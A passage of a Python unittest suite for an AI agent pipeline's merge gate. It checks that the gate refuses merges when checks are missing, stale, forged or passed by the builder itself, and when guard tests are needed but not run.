        self.commit_push({"package-lock.json": '{"a": 2}\n'})
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW", "MODULE TESTS")
        r = self.gate()
        self.assertEqual(r.returncode, 1)
        self.assertIn("OWNER SIGN: missing", r.stdout.splitlines())
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes, merge", "--means", "merge t")
        self.assertEqual(self.gate().returncode, 0)

    def test_a_planned_owner_sign_is_gated(self):
        # core review defect 6
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 1)
        self.assertIn("OWNER SIGN: missing", r.stdout.splitlines())

    # -- core review defect 4: the gate plans what merges

    def test_a_dirty_tree_is_refused(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.write({"app.js": "z()\n"})
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1],
                         "GATE REFUSED t: uncommitted changes in %s (commit and push them, or drop them)" % self.repo.dir)

    def test_agent_files_do_not_make_it_dirty(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.write({"agent_state.trim-2026-11-25.txt": "x\n"})
        self.assertEqual(self.gate().returncode, 0, self.gate().stdout)

    def test_an_unpushed_head_is_refused(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.commit_push({"app.js": "w()\n"}, push=False)
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: HEAD is not its pushed branch origin/feat")

    def test_no_upstream_is_a_note(self):
        self.git("checkout", "-q", "-b", "local-only")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertIn("note: no upstream: the gate plans this local HEAD", r.stdout.splitlines())

    # -- core review defect 3: --dir decides, not CLAUDE_PROJECT_DIR

    def test_claude_project_dir_does_not_move_the_plan(self):
        # the task's worktree bumps the lockfile; the main folder (CLAUDE_PROJECT_DIR of a hook or the
        # watch) does not: the plan must come from --dir, so OWNER SIGN is planned
        wt = os.path.join(self.repo.base, "wt_lock")
        self.git("worktree", "add", "-q", "-b", "feat-lock", wt, "feat")
        self.commit_push({"package-lock.json": '{"a": 2}\n'}, cwd=wt)
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW", "MODULE TESTS")
        r = self.gate(env={"CLAUDE_PROJECT_DIR": self.repo.dir}, dirpath=wt)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("OWNER SIGN: missing", r.stdout.splitlines())

    # -- core review defect 2: result lines written from the main repo count

    def test_lines_in_the_main_repos_state_count_for_a_worktree(self):
        wt = os.path.join(self.repo.base, "wt_t")
        self.git("worktree", "add", "-q", "-b", "feat-wt", wt, "feat")
        self.git("push", "-q", "-u", "origin", "feat-wt", cwd=wt)
        self.passes("DIFF SCAN", "BUILD", cwd=wt)                    # the task manager, in its worktree
        self.passes("RELATED TESTS")                                 # a deputy of the main manager, in main
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Check", "--evidence", "read it")
        r = self.gate(dirpath=wt)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    # -- re-check defect A: the newest line wins, and a removed worktree keeps its lines

    def test_the_newest_line_wins_across_files(self):
        wt = os.path.join(self.repo.base, "wt_a")
        self.git("worktree", "add", "-q", "-b", "feat-a", wt, "feat")
        self.git("push", "-q", "-u", "origin", "feat-a", cwd=wt)
        with open(os.path.join(wt, "agent_state.txt"), "a") as fh:
            # G9: within the task instance and at the branch's commit; the fail and the pass of one minute: fail wins
            for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
                fh.write("CHECK t %s: pass | by tm | at %s | ok | %s\n" % ((b,) + self.at_now()))
            fh.write("CHECK t PR REVIEW: fail | by t Check | at %s | a typo | %s\n" % self.at_now())
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t PR REVIEW: pass | by t Check | at %s | ok | %s\n" % self.at_now())
        r = self.gate(dirpath=wt)
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: fail (by t Check)", r.stdout.splitlines())

    def test_checks_gather_keeps_a_worktrees_lines_in_main(self):
        wt = os.path.join(self.repo.base, "wt_g")
        self.git("worktree", "add", "-q", "-b", "feat-g", wt, "feat")
        self.passes("DIFF SCAN", "BUILD", cwd=wt)
        self.ok("check", "other", "BUILD", "pass", "--by", "tm", "--evidence", OKF, cwd=wt)
        r = self.ok("checks", "gather", "t", "--dir", wt)
        self.assertEqual(r.stdout.strip(), "checks gather: t 2 lines")
        main = self.state()
        self.assertEqual(len([l for l in main.splitlines() if l.startswith("CHECK t ")]), 2)
        self.assertNotIn("CHECK other", main)
        self.assertEqual(self.ok("checks", "gather", "t", "--dir", wt).stdout.strip(), "checks gather: t 0 lines")

    # -- re-check defect B: an OWNER SIGN pass line is believed only when verified

    def test_state_add_refuses_a_check_line(self):
        r = self.af("state", "add", "CHECK t OWNER SIGN: pass | by owner | ok")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("agent-file.sh check", r.stderr)
        self.assertNotIn("CHECK t OWNER SIGN", self.state())

    def test_a_forged_owner_sign_line_is_not_accepted(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t OWNER SIGN: pass | by owner | at %s | ok | %s\n" % self.at_now())   # G9
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("OWNER SIGN: pass not verified, not accepted", r.stdout.splitlines())

    def test_a_verified_owner_sign_line_is_checked_again(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t OWNER SIGN: pass | by owner | at %s | owner order verified: yes merge it | "
                     "means: merge t | typed: - | %s\n" % self.at_now())                     # G9; section 53 A7
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.assertEqual(self.gate().returncode, 0, self.gate().stdout)
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho 'not found'\nexit 1\n")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("OWNER SIGN: pass not verified, not accepted", r.stdout.splitlines())

    def test_a_stored_owner_sign_needs_no_transcript_at_the_gate(self):
        # transcript-retention: the sign was verified when filed; days later the chat is deleted, the gate still believes it
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\n"
                                   "echo 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-25 13:40'\nexit 0\n")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it",
                "--means", "merge t", "--time", "2026-11-25 13:40")
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho 'not found'\nexit 1\n")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_check_owner_sign_passes_its_time(self):
        log = os.path.join(self.repo.base, "order.log")
        self.repo.write_bin_script("agent-owner-order.sh",
                                   "#!/usr/bin/env bash\nprintf '%%s\\n' \"$@\" > %s\necho verified\nexit 0\n" % log)
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it",
                "--means", "merge t", "--time", "2026-11-25 13:40")
        with open(log) as fh:
            args = fh.read().split("\n")
        self.assertEqual(args[args.index("--time") + 1], "2026-11-25 13:40")

    # -- core review defect 5: builders by name

    def test_the_task_manager_worker_and_deputy_are_builders_by_name(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        for who in ("t Task Manager", "t Worker 2", "t Worker 1: toast", "t Deputy"):
            with self.subTest(who=who):
                self.ok("check", "t", "PR REVIEW", "pass", "--by", who, "--evidence", "read it")
                r = self.gate()
                self.assertEqual(r.returncode, 1, r.stdout)
                self.assertIn("PR REVIEW: pass by the builder (%s), not accepted" % who, r.stdout.splitlines())

    def test_the_check_deputy_is_no_builder(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Check", "--evidence", "read it")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_results_from_a_file(self):
        path = os.path.join(self.repo.base, "report.txt")
        with open(path, "w") as fh:
            for b in ("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW"):
                fh.write("CHECK t %s: pass | by tm | at %s | ok | %s\n"            # section 44 F3: the commit
                         % (b, self.git("rev-parse", "HEAD").strip()[:12], time.strftime("%Y-%m-%d %H:%M")))
        r = self.gate("--results", path)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_results_from_a_report_with_indented_lines(self):
        # final review: the REPORT is written with state add, which refuses a line starting with CHECK,
        # so the REPORT carries the CHECK lines indented; --results reads them with the indent
        path = os.path.join(self.repo.base, "report.txt")
        with open(path, "w") as fh:
            fh.write("=== REPORT ===\nDONE PASS t\n")
            for b in ("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW"):
                fh.write("  CHECK t %s: pass | by t Check | at %s | ok | %s\n"     # section 44 F3: the commit
                         % (b, self.git("rev-parse", "HEAD").strip()[:12], time.strftime("%Y-%m-%d %H:%M")))
        r = self.gate("--results", path)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_the_base_defaults_to_the_working_branch(self):
        # owner 1A (section 17): a task merges into the working branch; there is no origin/main here
        self.git("push", "-q", "origin", "base:refs/heads/trunk")
        self.repo.set_conf("working_branch", "trunk")             # a setting (owner 2026-11-25, section 28)
        self.git("config", "--local", "auto-pipeline.workingbranch", "trunk")   # section 37 F10: stored by init or the start
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_the_base_follows_a_production_target(self):
        self.git("push", "-q", "origin", "base:refs/heads/main")
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("todo", "add", "p", "small", "publish it", "10", "--target", "production",
                "--owner-quote", "p can go live after done", "--means", "publish p to production")
        main_launched(self.repo.dir, "p")
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW"):
            self.ok("check", "p", b, "pass", "--by", "tm", "--evidence", OKF)
        r = self.af("checks", "gate", "p", "--dir", self.repo.dir)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_no_todo_line_needs_checks(self):
        r = self.af("checks", "gate", "ghost", "--dir", self.repo.dir, "--base", "base")
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        main_launched(self.repo.dir, "ghost")                       # section 44 F2
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW"):
            self.ok("check", "ghost", b, "pass", "--by", "tm", "--evidence", OKF)
        r = self.af("checks", "gate", "ghost", "--dir", self.repo.dir, "--base", "base", "--checks", "PR REVIEW")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_removed_brief_block_is_not_planned(self):
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "leave the ui check out", "--means", "leave out UI CHECK for t")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.assertEqual(self.gate().returncode, 0)

    def test_outcome_check_is_planned_for_every_task(self):
        # section 21: the PR-style review is the main check of every task, planned by the tool
        self.ok("todo", "add", "plain", "small", "x", "5")
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", "plain", b, "pass", "--by", "tm", "--evidence", OKF)
        r = self.af("checks", "gate", "plain", "--dir", self.repo.dir, "--base", "base")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED plain: PR REVIEW missing")

    def test_a_removed_tool_block_is_still_planned_when_the_diff_triggers_it(self):
        # a removal is recorded, but the gate recomputes the tool blocks from the diff
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("todo", "checks", "t", "BUILD")
        self.ok("todo", "checks", "t", "--remove", "BUILD", "--owner-quote", "no build needed here", "--means", "leave out BUILD for t")
        self.ok("todo", "checks", "t", "BUILD")
        self.passes("DIFF SCAN", "RELATED TESTS", "PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("BUILD: missing", r.stdout.splitlines())

    # -- the builder never accepts its own work (kick-off answer 2)

    def test_a_diff_read_by_the_builder_is_refused(self):
        self.ok("todo", "builder", "t", "t Deputy")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Deputy", "--evidence", "read my own diff")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: pass by the builder (t Deputy), not accepted", r.stdout.splitlines())
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: PR REVIEW by the builder")

    def test_the_builder_may_pass_the_tool_blocks(self):
        self.ok("todo", "builder", "t", "t Deputy")
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", "t", b, "pass", "--by", "t Deputy", "--evidence", OKF)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "check deputy", "--evidence", "read it")
        self.assertEqual(self.gate().returncode, 0)

    def test_a_worker_of_the_launch_records_is_a_builder(self):
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("LAUNCH a1: worker 1 | task t | t Worker 1: toast | since 2026-11-25 12:00 | pid 1 | by tm\n")
        self.ok("todo", "checks", "t", "UI CHECK")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        self.ok("check", "t", "UI CHECK", "pass", "--by", "t Worker 1: toast", "--evidence", "clicked it")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("UI CHECK: pass by the builder (t Worker 1: toast), not accepted", r.stdout.splitlines())

    def test_unknown_builder_is_accepted_with_one_note(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        notes = [l for l in r.stdout.splitlines() if l.startswith("note: builder unknown")]
        self.assertEqual(notes, ["note: builder unknown: PR REVIEW by tm accepted"])

    def test_builder_field_on_the_todo_line(self):
        r = self.ok("todo", "builder", "t", "t Deputy")
        self.assertIn("builder t Deputy", self.fields("t"))
        self.ok("todo", "add", "u", "small", "x", "5", "--builder", "u Deputy")
        self.assertIn("builder u Deputy", self.fields("u"))


class TestGuardTestsPlan(GateBase):
    """guard-tests-plan-gate: GUARD TESTS is in agent-level's BLOCKS exactly when it has guard tests to run; a filed
    fail refuses, planned or not, unless the owner's words removed the block. Each test files every other block."""

    CONF = "version=1\nrelated_cmd=python3 -m unittest {tests}\nguard_tests=tests/test_g.py\n"
    GUARD = ("import unittest\n\n\nclass TestNamed(unittest.TestCase):\n    def test_a(self):\n        x = 'tests.md'\n\n\n"
             "class TestReads(unittest.TestCase):\n    def test_b(self):\n        read('bin', 'seen.py')\n")

    def task(self, files, conf=None, before=None):
        """The base holds the conf, one guard and two rule files; the task's own diff is only `files`."""
        self.git("checkout", "-q", "-B", "feat", "base")
        base = {".gitignore": "__pycache__/\n", "agent_repo.conf": conf or self.CONF, "tests/test_g.py": self.GUARD,
                "rules/tests.md": "a\n", "rules/other.md": "a\n", "bin/seen.py": "a = 1\n"}
        base.update(before or {})
        self.write(base)
        self.git("add", "-f", *base)
        self.git("commit", "-q", "-m", "base files")
        self.git("tag", "-f", "base")
        self.write(files)
        self.git("add", *files)
        self.git("commit", "-q", "-m", "change")
        self.git("push", "-q", "-f", "-u", "origin", "HEAD")

    def others(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "MODULE TESTS")
        self.review()

    def review(self):
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Judge", "--evidence", "read it")

    def guard(self, verdict, env=None):
        self.ok("check", "t", "GUARD TESTS", verdict, "--by", "t Deputy", "--evidence", "ran them", env=env)

    def level(self):
        r = subprocess.run([os.path.join(self.repo.plugin_bin, "agent-level.sh"), "check", "--base", "base"],
                           cwd=self.repo.dir, capture_output=True, text=True,
                           env={k: v for k, v in os.environ.items() if k != "CLAUDE_PROJECT_DIR"})
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r.stdout.splitlines()

    def assert_pass(self, r=None):
        r = r or self.gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")

    def assert_refused(self, why, r=None):
        r = r or self.gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: GUARD TESTS %s" % why, r.stdout)

    def test_01_code_that_no_guard_reads_needs_no_line(self):
        self.task({"web.js": "z()\n"})
        self.others()
        lines = self.level()
        self.assertNotIn("GUARD TESTS", lines[0])
        self.assertIn("GUARD TESTS: none found (no rule file touched and no guard test reads a changed file) | run: -",
                      lines)
        self.assert_pass()

    def test_02_a_rule_file_a_guard_class_names_needs_the_line(self):
        self.task({"rules/tests.md": "b\n"})
        self.others()
        self.assert_refused("missing")

    def test_03_a_rule_file_no_class_names_runs_the_whole_guard_files(self):
        self.task({"rules/other.md": "b\n"})
        self.others()
        self.assertIn("GUARD TESTS: tests/test_g.py | run: python3 -m unittest tests/test_g.py", self.level())
        self.assert_refused("missing")

    def test_04_a_guard_of_test_functions_only_runs_whole_on_a_rule_touch(self):
        self.task({"rules/tests.md": "b\n"}, before={"tests/test_g.py": "def test_a():\n    open('rules/tests.md')\n"})
        self.others()
        self.assertIn("GUARD TESTS: tests/test_g.py | run: python3 -m unittest tests/test_g.py", self.level())
        self.assert_refused("missing")

    def test_05_a_code_file_a_guard_reads_needs_the_line(self):
        self.task({"bin/seen.py": "a = 2\n"})
        self.others()
        self.assert_refused("missing")

    def test_06_a_filed_fail_refuses_though_not_planned(self):
        self.task({"web.js": "z()\n"})
        self.others()
        self.guard("fail")
        self.assert_refused("fail")

    def test_07_a_newer_pass_clears_the_fail(self):
        self.task({"web.js": "z()\n"})
        self.others()
        self.guard("fail")
        self.guard("pass", env={"AGENT_FAKE_NOW": "2098-01-01 10:00"})     # same minute: a fail wins
        self.assert_pass(self.gate(env={"AGENT_FAKE_NOW": "2098-01-01 10:05"}))

    def test_08_asked_by_name_in_the_todo_checks(self):
        self.task({"web.js": "z()\n"})
        self.ok("todo", "checks", "t", "PR REVIEW,GUARD TESTS")
        self.others()
        self.assert_refused("missing")

    def test_09_docs_only_with_a_filed_fail(self):
        self.task({"docs/a.md": "b\n"})
        self.others()
        self.guard("fail")
        self.assert_refused("fail")

    def test_10_a_block_the_owners_words_removed_stays_out(self):
        self.task({"web.js": "z()\n"})
        self.others()
        self.guard("fail")
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        r = self.af("todo", "checks", "t", "--remove", "GUARD TESTS", "--owner-quote", "the guard tests can wait",
                    "--means", "leave out GUARD TESTS for t")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assert_pass()

    def test_11_a_later_commit_that_touches_a_rule_file(self):
        self.task({"web.js": "z()\n"})
        self.others()
        self.commit_push({"rules/tests.md": "c\n"})
        self.review()
        self.assert_refused("missing")

    def test_12_a_rule_change_merged_in_from_the_base_is_not_the_tasks(self):
        self.task({"web.js": "z()\n"})
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push({"rules/tests.md": "c\n"})
        self.git("checkout", "-q", "feat")
        self.git("merge", "-q", "--no-ff", "-m", "merge base", "trunk")
        self.git("push", "-q", "origin", "feat")
        self.others()
        self.assert_pass(self.gate("--base", "trunk"))

    def test_13_a_deleted_rule_file_needs_the_line(self):
        self.task({"web.js": "z()\n"})
        self.git("rm", "-q", "rules/other.md")
        self.git("commit", "-q", "-m", "drop a rule file")
        self.git("push", "-q", "origin", "feat")
        self.others()
        self.assert_refused("missing")

    def test_14_a_heavy_guard_set_is_not_asked(self):
        self.task({"rules/tests.md": "b\n"}, conf=self.CONF + "guard_seconds=300\n")
        self.others()
        self.assert_pass()

    def test_14_no_guards_listed_is_not_asked(self):
        self.task({"rules/tests.md": "b\n"}, conf=self.CONF.replace("guard_tests=tests/test_g.py\n", ""))
        self.others()
        self.assert_pass()

    def test_15_wide_scope_with_no_guard_near_the_change(self):
        self.task({"apps/b/x.js": "z()\n"},
                  conf="version=1\nrelated_scope=wide\nrelated_cmd=npx jest {tests}\nguard_tests=apps/a/g.test.js\n",
                  before={"apps/a/package.json": '{"name":"a"}', "apps/b/package.json": '{"name":"b"}',
                          "apps/a/g.test.js": "walk()\n", "apps/b/x.js": "a()\n"})
        self.others()
        lines = self.level()
        self.assertNotIn("GUARD TESTS", lines[0])
        self.assertEqual([l for l in lines if l.startswith("GUARD TESTS:")],
                         ["GUARD TESTS: none found (no rule file touched and no guard test reads a changed file) | run: -"])
        self.assert_pass()

    def test_16_a_plan_that_cannot_be_computed_stops_the_gate(self):
        self.task({"web.js": "z()\n"})
        self.others()
        r = self.gate("--base", "nope")
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        self.assertNotIn("GATE PASS", r.stdout)

    # guard-tests-stale-and-walkers: a rule file runs the whole guard files; an older pass does not count

    OLD = "older than a rule file change"
    LONG = "1\n2\n3\n4\n5\n6\n7\n8\n"

    def run_line(self, *files):
        return "GUARD TESTS: %s | run: python3 -m unittest %s" % (", ".join(files), " ".join(files))

    def passed(self, files, **kw):
        """The task's own diff is `files`; every block has its pass at this head."""
        self.task(files, **kw)
        self.others()
        self.guard("pass")

    def later(self, files):
        self.commit_push(files)
        self.review()

    def trunk(self, files):
        """A commit on the base, then merged into the task; a conflict is left open."""
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push(files)
        self.git("checkout", "-q", "feat")
        r = subprocess.run(["git", "-C", self.repo.dir, "merge", "-q", "--no-ff", "-m", "merge base", "trunk"],
                           capture_output=True, text=True)
        if r.returncode == 0:
            self.git("push", "-q", "origin", "feat")
        return r.returncode

    def test_17_a_rule_file_one_class_names_runs_the_whole_file_for_the_walkers(self):
        walker = self.GUARD.replace("read('bin', 'seen.py')", "os.listdir('rules')")
        self.task({"rules/tests.md": "b\n"}, before={"tests/test_g.py": walker})
        self.assertIn(self.run_line("tests/test_g.py"), self.level())

    def test_18_two_guard_files_both_whole_though_one_names_the_rule(self):
        conf = self.CONF.replace("tests/test_g.py", "tests/test_g.py,tests/test_h.py")
        self.task({"rules/tests.md": "b\n"}, conf=conf, before={"tests/test_h.py": "def test_a():\n    pass\n"})
        self.assertIn(self.run_line("tests/test_g.py", "tests/test_h.py"), self.level())

    def test_19_a_code_file_a_guard_reads_runs_the_class_only(self):
        self.task({"bin/seen.py": "a = 2\n"})
        self.assertIn(self.run_line("tests/test_g.py::TestReads"), self.level())

    def test_20_a_guard_of_another_language_in_an_unrelated_package_stays_out(self):
        conf = self.CONF.replace("tests/test_g.py", "tests/test_g.py,apps/a/g.test.ts")
        self.task({"rules/tests.md": "b\n"}, conf=conf,
                  before={"apps/a/package.json": '{"name":"a"}', "apps/a/g.test.ts": "walk()\n"})
        self.assertIn(self.run_line("tests/test_g.py"), self.level())

    def test_21_wide_scope_runs_every_python_guard_on_a_rule_file(self):
        conf = ("version=1\nrelated_scope=wide\nrelated_cmd=python3 -m unittest {tests}\n"
                "guard_tests=tests/test_g.py,apps/a/test_w.py\n")
        self.task({"rules/tests.md": "b\n"}, conf=conf,
                  before={"apps/a/package.json": '{"name":"a"}', "apps/a/test_w.py": "def test_a():\n    pass\n"})
        self.assertIn(self.run_line("apps/a/test_w.py", "tests/test_g.py"), self.level())

    def test_22_a_rule_file_changed_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n"})
        self.later({"rules/tests.md": "c\n"})
        r = self.gate()
        self.assert_refused(self.OLD, r)
        self.assertIn("a rule or guard file changed after it (rules/tests.md)", r.stdout)

    def test_23_a_guard_file_changed_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n"})
        self.later({"tests/test_g.py": self.GUARD + "# more\n"})
        self.assert_refused(self.OLD)

    def test_24_a_code_commit_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n"})
        self.later({"web.js": "z()\n"})
        self.assert_pass()

    def test_25_a_base_merge_with_another_rule_file_then_own_code(self):
        self.passed({"rules/tests.md": "b\n"})
        self.assertEqual(self.trunk({"rules/other.md": "c\n"}), 0)
        self.review()
        self.assert_pass(self.gate("--base", "trunk"))
        self.later({"web.js": "z()\n"})
        self.assert_pass(self.gate("--base", "trunk"))

    def test_26_a_base_merge_near_the_tasks_lines_then_own_code(self):
        self.passed({"rules/tests.md": self.LONG.replace("2", "two")}, before={"rules/tests.md": self.LONG})
        self.assertEqual(self.trunk({"rules/tests.md": self.LONG.replace("4", "four")}), 0)
        self.later({"web.js": "z()\n"})
        self.assert_pass(self.gate("--base", "trunk"))

    def test_27_a_rule_conflict_resolved_by_hand_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n"})
        self.assertNotEqual(self.trunk({"rules/tests.md": "t\n"}), 0)
        self.write({"rules/tests.md": "b and t\n"})
        self.git("commit", "-q", "-a", "--no-edit")
        self.git("push", "-q", "origin", "feat")
        self.review()
        self.assert_refused(self.OLD, self.gate("--base", "trunk"))

    def test_28_a_rule_edit_and_its_undo_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n"})
        self.commit_push({"rules/other.md": "c\n"})
        self.later({"rules/other.md": "a\n"})
        self.assert_pass()

    def test_29_a_new_pass_at_the_head(self):
        self.passed({"rules/tests.md": "b\n"})
        self.later({"rules/tests.md": "c\n"})
        self.guard("pass")
        self.assert_pass()

    def test_32_a_base_merge_that_brings_the_tasks_own_rule_change(self):
        self.passed({"rules/tests.md": "b\n", "rules/other.md": "b\n"})
        self.assertEqual(self.trunk({"rules/tests.md": "b\n", "notes.txt": "n\n"}), 0)
        self.review()
        self.assert_pass(self.gate("--base", "trunk"))

    def moved_after_the_pass(self, name, before, first, then, **task):
        """Base `before`, the task's change `first` with its pass, then a commit that only moves it: `then`."""
        files = dict({name: first}, **task)
        self.passed(files, before={name: before})
        self.later({name: then})
        r = self.gate()
        self.assert_refused(self.OLD, r)
        self.assertIn("changed after it (%s" % name, r.stdout)

    def test_33_an_added_rule_line_moved_from_the_top_to_the_bottom(self):
        self.moved_after_the_pass("rules/tests.md", self.LONG, "new\n" + self.LONG, self.LONG + "new\n")

    def test_34_an_added_return_moved_to_another_test_of_a_guard_file(self):
        two = "def test_x():\n    a = 1\n    assert a\n\n\ndef test_y():\n    b = 1\n    assert b\n"
        self.moved_after_the_pass("tests/test_g.py", two, two.replace("    a = 1\n", "    return\n    a = 1\n"),
                                  two.replace("    b = 1\n", "    return\n    b = 1\n"), **{"rules/tests.md": "b\n"})

    def test_35_the_other_copy_of_a_repeated_line_deleted(self):
        both = "a\ndup\n1\n2\n3\n4\n5\n6\ndup\nz\n"
        self.moved_after_the_pass("rules/tests.md", both, both.replace("a\ndup\n", "a\n"), both.replace("dup\nz\n", "z\n"))

    def broken_git(self, words, code=129):
        """The env of a gate whose git fails for the calls that hold `words`."""
        shim = os.path.join(self.repo.base, "shim")
        os.makedirs(shim, exist_ok=True)
        with open(os.path.join(shim, "git"), "w") as fh:
            fh.write('#!/bin/sh\ncase "$*" in *"%s"*) exit %d;; esac\nexec "%s" "$@"\n' % (words, code, shutil.which("git")))
        os.chmod(os.path.join(shim, "git"), 0o755)
        return {"PATH": shim + os.pathsep + os.environ["PATH"]}

    def refused_with_git_broken(self, words, named, code=129):
        self.passed({"rules/tests.md": "b\n"})
        self.later({"web.js": "z()\n"})
        r = self.gate(env=self.broken_git(words, code))
        self.assert_refused(self.OLD, r)
        self.assertIn("changed after it (%s)" % named, r.stdout)
        self.assert_pass()

    def test_36_a_changed_file_list_git_cannot_give_does_not_stand(self):
        self.refused_with_git_broken("diff --no-renames --name-only -z", "git could not list the changed files")

    def test_37_a_merge_tree_that_fails_does_not_stand(self):
        self.refused_with_git_broken("merge-tree --write-tree", "rules/tests.md")

    def test_38_a_rule_file_name_with_a_glob_character_is_taken_literally(self):
        self.passed({"rules/*.md": "b\n"})
        self.later({"rules/sub/note.md": "n\n"})        # the glob would match it; it is no rule file
        self.assert_pass()
        self.later({"rules/*.md": "c\n"})
        self.assert_refused(self.OLD)

    # guard-pass-code-conflict: a hand-resolved conflict in another file leaves the pass; one in a rule file does not

